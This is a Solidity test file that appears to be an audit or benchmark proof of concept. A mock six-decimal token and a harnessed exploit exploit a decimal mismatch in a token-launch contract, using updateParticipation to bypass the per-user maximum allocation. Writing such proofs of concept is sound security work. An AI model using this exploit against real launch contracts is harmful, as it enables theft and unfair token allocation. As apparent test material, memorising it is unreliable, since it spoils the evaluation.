// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract SixDecimalToken_231_L07_r1 {
    string public name = "USDC";
    string public symbol = "USDC";
    uint8 public decimals = 6;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        require(balanceOf[msg.sender] >= amount, "balance");
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        uint256 allowed = allowance[from][msg.sender];
        if (allowed != type(uint256).max) {
            require(allowed >= amount, "allowance");
            allowance[from][msg.sender] = allowed - amount;
        }
        require(balanceOf[from] >= amount, "balance");
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract Exploit_231_L07_r1 is ExhibitHarness {
    SixDecimalToken_231_L07_r1 internal lowDecToken;

    bytes32 internal constant GROUP_ID = keccak256("low-decimal-group");
    bytes32 internal constant USER_ID = keccak256("attacker-user");
    bytes32 internal constant PART1 = keccak256("part1");
    bytes32 internal constant PART2 = keccak256("part2");

    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = vm.addr(0xA11CE);
        _attacker(attacker);

        lowDecToken = new SixDecimalToken_231_L07_r1();
        _createGroup();
        _participate(attacker);
        _update(attacker);

        ParticipationInfo memory info = launch.getParticipationInfo(PART2);
        assertGt(
            info.tokenAmount,
            3000 * 10 ** launch.tokenDecimals(),
            "maxTokenAmountPerUser bypassed"
        );
    }

    function _createGroup() internal {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1e6, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 500 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(),
            status: LaunchGroupStatus.ACTIVE
        });

        vm.startPrank(manager);
        launch.createLaunchGroup(GROUP_ID, address(lowDecToken), cfg, settings);
        vm.stopPrank();
    }

    function _participate(address attacker) internal {
        lowDecToken.mint(attacker, 3e21);

        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            launchParticipationId: PART1,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(lowDecToken),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(attacker);
        lowDecToken.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _update(address attacker) internal {
        uint256 newTokenAmount = 2e33;

        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            prevLaunchParticipationId: PART1,
            newLaunchParticipationId: PART2,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: newTokenAmount,
            currency: address(lowDecToken),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(attacker);
        launch.updateParticipation(req, sig);
        vm.stopPrank();
    }
}
